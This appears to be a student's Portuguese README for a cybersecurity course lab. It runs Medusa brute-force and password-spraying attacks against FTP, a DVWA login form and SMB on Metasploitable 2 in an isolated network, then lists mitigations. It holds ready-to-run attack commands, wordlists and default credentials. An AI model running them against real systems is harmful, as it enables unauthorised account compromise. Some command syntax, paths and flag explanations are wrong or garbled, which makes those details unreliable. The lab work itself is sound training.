# DIO-Desafio

# Simulação de Ataques de Força Bruta com Kali Linux e Medusa

Projeto prático desenvolvido para o desafio de Cibersegurança da **DIO (Digital Innovation One)**. O objetivo deste laboratório é simular ataques de força bruta e *password spraying* em um ambiente controlado e isolado, compreendendo como as falhas ocorrem na prática e como aplicar contramedidas eficientes.

> **Aviso Legal:** Todos os testes documentados neste repositório foram realizados exclusivamente em um ambiente virtualizado isolado (Host-Only) para fins educacionais. O uso dessas técnicas contra alvos sem autorização prévia é ilegal ok? ok.

---

## 1. Arquitetura do Ambiente (Laboratório)

O laboratório foi configurado no **Oracle VirtualBox** utilizando uma rede isolada (**Host-Only Adapter**) para garantir que o tráfego de ataque não saia para a rede externa.

* **Máquina Atacante:** Kali Linux (`IP: 192.168.56.102`)
* **Máquina Alvo:** Metasploitable 2 (`IP: 192.168.56.101`)
* **Ferramentas Principais:** Medusa, Enum4linux, Nmap, cURL.

### Preparação das Wordlists
Para agilizar a demonstração em laboratório, foram criadas listas personalizadas na pasta `/wordlists`:

```bash
# Criando lista de usuários
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt

# Criando lista de senhas
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
```

---

## 2. Execução dos Cenários de Ataque

### Cenário 1: Força Bruta no Serviço FTP
O protocolo FTP transmite dados (incluindo credenciais) em texto claro e, sem bloqueio de tentativas, torna-se vulnerável a testes automatizados.

**Comando Medusa (FTP):**
```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6
```
* `-h`: IP do alvo.
* `-U` / `-P`: Caminhos das wordlists de usuários e senhas.
* `-M ftp`: Módulo do serviço alvo.
* `-t 6`: Número de threads (conexões simultâneas).

**Validação:**
Após o Medusa retornar `[SUCCESS]`, o acesso foi validado via terminal:
```bash
ftp 192.168.56.101
```
Connected to 192.168.56.101.
220 (vsFTPd 2.3.4)
Name (192.168.56.101:kali): msfadmin
331 Please specify the password.
Password: **mfsadmin**
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.

---

### Cenário 2: Automação em Formulário Web (DVWA)
Neste cenário, o alvo é a aplicação **DVWA (Damn Vulnerable Web Application)** configurada no nível de segurança *Low*.

**Análise da Requisição:**
Inspecionando o formulário de login (`http://192.168.56`), identificamos os parâmetros enviados via método `POST` (`username`, `password`, `Login`) e a mensagem de erro retornada quando o login falha (`Login failed`).

**Comando Medusa (HTTP Form):**
```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M http \
-m PAGE: '/dwva/login.php' \
-m FORM: 'username=^USER^&password=^PASS^&Login=Login' \
-m 'Fail=Login failed' -t 6
```
* `O trecho medusa -h 192.168.56.101 -U users.txt -P pass.txt -M http é o comando base para executar o Medusa contra um host local (192.168.56.101); no entanto, o uso de "-M http" entra em conflito com os parâmetros "FORM": e "PAGE":`
* `-m 'Fail=Login failed'. Especifica a opção ou condição de falha específica do módulo, instruindo a ferramenta a buscar o texto exato "Login failed" na resposta do servidor para identificar uma tentativa de autenticação malsucedida`
* `-m FORM: — Indica ao módulo de formulários web do Medusa que a string a seguir define os parâmetros do corpo de uma requisição HTTP POST. (Observação:, em geral, não deve haver espaço entre FORM: e a aspa simples de abertura).
username=^USER^&password=^PASS^ — Mapeia os nomes dos campos de entrada HTML (username e password) para os marcadores internos do Medusa (^USER^ e ^PASS^), que são substituídos dinamicamente por entradas provenientes de suas listas de nomes de usuário e senhas durante a execução.
&Login=Login — Passa o parâmetro estático do botão de envio (submit) exigido pela aplicação web alvo para processar o envio do formulário.`
* `-m PAGE: — Indica ao módulo de formulários web do Medusa o caminho relativo exato no servidor web para o qual o formulário de login é enviado. (Assim como no caso de FORM:, remova o espaço entre PAGE: e as aspas de abertura, para que o shell interprete o conteúdo como um único argumento).
'/dwva/login.php' — Especifica o caminho do endpoint. O caminho de instalação padrão do Damn Vulnerable Web Application é /dvwa/login.php; portanto, verifique a grafia do diretório no seu servidor de laboratório para evitar erros do tipo "404 Not Found".`

---

### Cenário 3: Enumeração de Usuários e Password Spraying em SMB
O *Password Spraying* evita o bloqueio de contas ao testar **uma única senha comum** contra **vários usuários**, em vez de testar várias senhas em um único usuário.

**1. Enumeração de Usuários (Enum4linux):**
Antes do ataque, listamos os usuários válidos do sistema via SMB:
```bash
enum4linux -a 192.168.56.101 | tee enum4_output.txt
```

**2. Comando Medusa (SMB):**
Com a lista de usuários reais extraída (`smb_users.txt`), executamos o spraying com a senha padrão `msfadmin`:
```bash
medusa -h 192.168.56.101 -U smb_users.txt -p senhas_spray.txt -M smbnt -t 2 -T 50
```
* `-p`: Define uma única senha fixa para testar em toda a lista `-U`.
* `-M smbnt`: Módulo para autenticação SMB/Windows/Samba.
* `-t 2`:  é uma das duas tredes simulataneas.
* `-T 50`: Significa ate 50 hosts em paralelo.
---

## 3. Medidas de Mitigação e Prevenção

Para proteger ambientes reais contra os ataques simulados neste projeto, recomenda-se a aplicação das seguintes camadas de defesa:

1. **Bloqueio de Conta e Rate Limiting:**
   * Implementar ferramentas como **Fail2Ban** no Linux para banir temporariamente IPs após X tentativas falhas em serviços como FTP, SSH e SMB.
   * Configurar políticas de *Account Lockout* no Active Directory / Samba (ex: bloquear conta por 15 minutos após 5 erros).
2. **Autenticação Multifator (MFA):**
   * Exigir um segundo fator de autenticação (token, app autenticador) inviabiliza o acesso mesmo que a senha seja descoberta.
3. **Política de Senhas Fortes:**
   * Exigir senhas complexas (mínimo de 12 caracteres, letras, números e símbolos) e bloquear o uso de senhas comuns ou padrão de fábrica.
4. **Proteção em Aplicações Web:**
   * Implementar **CAPTCHA** (como reCAPTCHA) após 2 ou 3 tentativas falhas de login.
5. **Segurança de Protocolos:**
   * Substituir **FTP** por **SFTP** ou **FTPS** (tráfego criptografado).
   * Desabilitar protocolos legados (como SMBv1) e restringir o acesso anônimo para impedir enumeração de usuários.

---

## 4. Evidências (Screenshots)
*(Adicione aqui as imagens salvas na pasta `/images`)*

<img width="1280" height="800" alt="voila" src="https://github.com/user-attachments/assets/5d313a8e-3820-4c4e-aab4-108a31ca82ec" />
<img width="1280" height="800" alt="users enum" src="https://github.com/user-attachments/assets/f255025d-41d8-4e96-b16d-9d7c09fec8e5" />
<img width="1280" height="800" alt="successful ftp" src="https://github.com/user-attachments/assets/29890124-f845-4b75-a596-79c6635656f6" />
<img width="1280" height="800" alt="Passusers" src="https://github.com/user-attachments/assets/e73be59a-5529-4921-90b2-c5b9dd287760" />
<img width="1280" height="800" alt="ftp" src="https://github.com/user-attachments/assets/f89cf6d4-8961-4224-9be7-bcddae0f4149" />
<img width="1280" height="800" alt="commands" src="https://github.com/user-attachments/assets/2fed5d61-7327-44c5-9d39-f6240df1cb33" />
<img width="1280" height="800" alt="checkmark" src="https://github.com/user-attachments/assets/a6463921-42d5-482d-b194-678f1bfb82ab" />
